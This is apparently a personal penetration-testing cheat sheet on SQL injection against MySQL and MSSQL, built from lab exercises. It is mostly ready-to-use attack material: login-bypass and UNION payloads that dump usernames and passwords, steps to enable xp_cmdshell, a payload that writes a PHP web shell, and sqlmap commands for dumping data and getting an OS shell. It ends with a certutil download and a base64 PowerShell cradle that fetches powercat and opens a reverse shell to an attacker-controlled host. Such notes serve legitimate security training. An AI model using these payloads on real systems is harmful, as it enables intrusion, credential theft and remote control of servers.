
MYSQL Commands AND MSSQL commands

1. Break the syntax ' and "
Get the error
2. Determine the SQL Database
Most common MySQL(mariadb opensource fork), and MSSQL

```
offsec' OR 1=1 -- //
```

By forcing the closing quote on the _uname_ value and adding an _OR 1=1_ statement followed by a _--_ comment separator and two forward slashes (_//_), we can prematurely terminate the SQL statement.

MySQL accepts both _version()_ and _@@version_ statements.

```
' or 1=1 in (select @@version) -- //
```


## **Error-based SQLi** 
is a technique where you **intentionally cause a database error** that **leaks information** (like DB version, user, etc.) in the **error message** itself.

Instead of dumping data through the web app logic (e.g., via `SELECT * FROM users`), you're making the DB engine **throw an error that includes your data**.

In SQL, `IN` is a **comparison operator** that checks **if a value exists in a list or subquery result**.

## Union Based
`UNION SELECT` Work?**
    
3. **Combining Results:**
    
    - The `UNION` keyword combines the results of two `SELECT` statements.
    - For example: sql Copy code `SELECT id, name FROM users UNION SELECT id, title FROM posts;` This combines rows from both queries into one result set.
4. **Column Count Matching:**
    
    - Both `SELECT` queries must have the **same number of columns**.
    - The data types of the columns should also be compatible (e.g., you cannot combine text with numbers unless casting is allowed).
5. **Exploitation in SQL Injection:**
    
    - Attackers exploit this feature by injecting `UNION SELECT` payloads into vulnerable SQL queries.
    - For instance, if the original query is: sql Copy code `SELECT id, email, password FROM users WHERE email = 'input' AND password = 'input';` An attacker might inject: sql Copy code `' UNION SELECT 1,2,3,4-- -` This tricks the application into combining the attacker's query with the original query.

---

#### **Steps in Exploitation Using `UNION SELECT`**

#### **Step 1: Test the Number of Columns**

Attackers must match the number of columns in the original query. To do this, they inject queries like:

sql

Copy code

`' UNION SELECT 1-- - ' UNION SELECT 1,2-- - ' UNION SELECT 1,2,3-- - ' UNION SELECT 1,2,3,4-- -`

They observe the application's response to determine when it stops throwing errors, indicating the correct column count.

---

#### **Step 2: Identify Reflected Columns**

Once the number of columns is identified, attackers test which columns are reflected in the application's output:

sql

Copy code

`' UNION SELECT 1,'a','b','c'-- -`

If the response includes `"c"`, the fourth column is displayed, and attackers place their payloads in that column.

---

#### **Step 3: Inject Data to Retrieve Information**

Attackers use `UNION SELECT` to inject queries that retrieve sensitive information. Examples include:

- **Enumerate Databases:** sql Copy code 
```
' UNION SELECT 1,2,3,schema_name FROM information_schema.schemata-- -`  
```
- **List Tables:** 
```
' UNION SELECT 1,2,3,table_name FROM information_schema.tables WHERE table_schema='[MAIN]'-- -
```

CHANGE MAIN TO THE DATABASE

- **List Columns in a Table:** 
```
' UNION SELECT 1,2,3,column_name FROM information_schema.columns WHERE table_name='users'-- -
```
    CHANGE USERS TO THE TABLE
- **Dump Data:** 
    
```
' UNION SELECT 1,2,3,CONCAT(username, ':', password) FROM users-- -
```
    CHANGE COLUMNS YOU WANT, TO THAT PRESENT



## 💻 SQL Injection to RCE

### 🧠 Manual Code Execution

#### 🎯 Target: Microsoft SQL Server

**Connect to MSSQL using Impacket:**
```bash
impacket-mssqlclient Administrator:Lab123@192.168.50.18 -windows-auth
```

**Enable xp_cmdshell:**
```sql
EXECUTE sp_configure 'show advanced options', 1;
RECONFIGURE;
EXECUTE sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```
- ✅ Enables Windows command execution through SQL.

**Execute a command via xp_cmdshell:**
```sql
EXECUTE xp_cmdshell 'whoami';
```
**Response:**
```
nt service\mssql$sqlexpress
```
- 🟢 We can run OS commands with MSSQL privileges.

---

#### 🎯 Target: MySQL (with UNION SQLi)

**Write a PHP Webshell using SQLi:**
```sql
' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null 
INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //
```

📄 **Written File:**
```php
<?php system($_REQUEST['cmd']); ?>
```

- ✅ PHP web shell created
- 🔍 Access via browser:
  ```
  http://target-ip/tmp/webshell.php?cmd=id
  ```

**Output:**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
- 🟢 Code is running as `www-data`

---

## ⚙️ Automating the Attack with sqlmap

### 🔍 Discovering SQLi

**Command:**
```bash
sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user
```

**Detected:**
- ✅ Parameter `user` vulnerable to **time-based blind SQLi**
- ✅ DBMS: **MySQL**
- ✅ Web server: **Apache on Debian**

---

### 🧠 Dumping Data

**Command:**
```bash
sqlmap -u http://192.168.50.19/blindsqli.php?user=1 -p user --dump
```

**Output:**
```
Database: offsec
Tables: customers, users

Table: users
Columns: id, username, password, description

Dumped Users:
- admin : 21232f297a57a5a743894a0e4a801fc3
- try harder : f9664ea1803311b35f
```

- 🟡 Time-based blind = **slow** but effective
- ✅ Cracked `admin` hash reveals `admin`

---

### 🐚 Getting OS-Shell with sqlmap

**Step 1: Save POST request from Burp**
```http
POST /search.php HTTP/1.1
...
item=test
```

**Step 2: Run with os-shell**
```bash
sqlmap -r post.txt -p item --os-shell --web-root="/var/www/html/tmp"
```

**During Execution:**
- Prompted for web language → `4` (PHP)
- sqlmap uploads stager → then webshell

**Access Confirmed:**
```
os-shell> id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

```
os-shell> pwd
/var/www/html/tmp
```

- ✅ Fully interactive shell achieved over SQLi
- ⚠️ Not stealthy, due to high request volume

---

## 🧠 Key Takeaways

| Technique           | Target           | Priv Required | Outcome                        |
|---------------------|------------------|---------------|--------------------------------|
| xp_cmdshell         | MSSQL            | Admin user    | Native OS command execution   |
| SELECT INTO OUTFILE | MySQL            | File write    | Web shell on server           |
| sqlmap --dump       | Any SQLi         | None          | Full DB dump + credentials    |
| sqlmap --os-shell   | WebSQLi w/ write | None          | Full OS shell via webshell    |

- 🌀 SQLi can move from data exfiltration → full RCE
- 🔐 Always test for privilege level (www-data, SYSTEM, etc.)
- 📛 Avoid `sqlmap` first in stealth-sensitive environments

```
admin';EXEC xp_cmdshell 'certutil -urlcache -f http://192.168.45.184:8000/rev.ps1';--
```

Let's host a Powercat.ps1 file using webserver on Kali machine:

cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 . && sudo python3 -m http.server 80


Then, let's convert a powershell download cradle (payload) to base64 format by using base64.ps1 script:

$Text =  "IEX(New-Object System.Net.WebClient).DownloadString('http://Kali_IP/powercat.ps1');powercat -c Kali_IP -p 443 -e powershell"
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText =[Convert]::ToBase64String($Bytes)
$EncodedText

Start the listener>

sudo nc -lnvp 443

and lastly,

' EXEC xp_cmdshell 'powershell -E [here]'; -- 

The [here] part should be replaced with output of pwsh -f base.ps1 command